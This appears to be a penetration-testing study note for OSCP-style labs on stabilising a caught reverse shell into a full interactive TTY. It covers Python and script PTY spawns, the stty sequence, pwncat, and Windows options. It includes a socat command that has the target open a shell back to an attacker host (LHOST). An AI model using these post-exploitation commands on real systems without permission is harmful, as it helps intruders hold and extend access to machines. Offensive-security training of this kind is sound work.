---
tags: [methodology, oscp-tip]
---
# Shell Upgrade and TTY

> A raw `nc` shell is fragile and half-broken. Upgrade it to a full interactive PTY immediately or you'll lose
> work to a stray Ctrl-C and can't run `sudo`, `ssh`, `vi`, or use tab-completion.
> Related: [[Reverse and Bind Shells]] · [[Foothold MOC]] · [[Linux PrivEsc MOC]]

> Bind shells stabilise identically to reverse shells — the direction the connection was opened makes no
> difference once you have the session. The socat-PTY **bind** payload in [[Reverse and Bind Shells]] lands a full
> TTY directly and skips all of this.

## Why a raw shell is bad
A caught `nc` shell has no controlling terminal (TTY). Consequences: **Ctrl-C kills your whole shell** (not the
running program), no tab-completion, no command history, no job control, and interactive programs that require a
TTY (`su`, `sudo` sometimes, `ssh`, `passwd`, `vi`, text editors, some exploits) simply fail or hang.

## The Linux PTY upgrade (memorise cold — you'll do it every box)
```bash
# 1) Spawn a PTY with Python (try python3, then python):
python3 -c 'import pty; pty.spawn("/bin/bash")'
# 2) Background the shell:  Ctrl-Z
# 3) On YOUR box, fix the local terminal and foreground:
stty raw -echo; fg
# (press Enter a couple of times)
# 4) In the shell, set term type and size:
export TERM=xterm
stty rows 50 columns 200        # match your real terminal (get values with `stty size` locally)
```
After this you have arrow keys, history, tab-completion, Ctrl-C behaves, and `sudo`/`ssh`/editors work.

### If Python isn't installed, other PTY spawns
```bash
script -qc /bin/bash /dev/null           # `script` is very commonly present
/usr/bin/expect -c 'spawn /bin/bash; interact'
perl -e 'exec "/bin/bash";'
# or just use socat (below) for a full PTY in one step
```

## socat — a fully-interactive shell in one shot (if socat is on the target or you can transfer it)
```bash
# On attacker (listener with a PTY):
socat file:`tty`,raw,echo=0 tcp-listen:443
# On target:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:LHOST:443
```
This gives a proper TTY with no stty gymnastics. Transfer a static `socat` binary if it's missing.
→ [[File Transfers]]

## pwncat — auto-upgrade + file transfer
`pwncat-cs -lp 443` catches the shell and stabilises the PTY for you, plus `upload`/`download` and persistence
helpers. The lowest-friction option when it's available.

## Windows shells
Windows doesn't have PTYs the same way. Improve life by:
- Preferring **`evil-winrm`** (a real PowerShell) once you have creds. → [[5985 - WinRM]]
- **`ConPtyShell`** (Invoke-ConPtyShell) → a fully interactive Windows shell with resizing.
- For a raw `nc.exe` shell, just accept it's basic; run commands non-interactively.

## After stabilising — hygiene
```bash
export TERM=xterm-256color
export PATH=$PATH:/usr/local/bin:/usr/bin:/bin:/sbin    # some shells start with a broken PATH
```

## Pitfalls  #rabbit-hole
- Forgetting `stty raw -echo; fg` on your side → double-typed characters, no arrow keys.
- Wrong rows/columns → editors and pagers render garbled. Set them.
- Running `sudo`/`su` in a non-TTY shell and it hangs → that's the symptom; upgrade first.
- Losing the shell to Ctrl-C mid-privesc because you never upgraded — the most common self-inflicted wound.
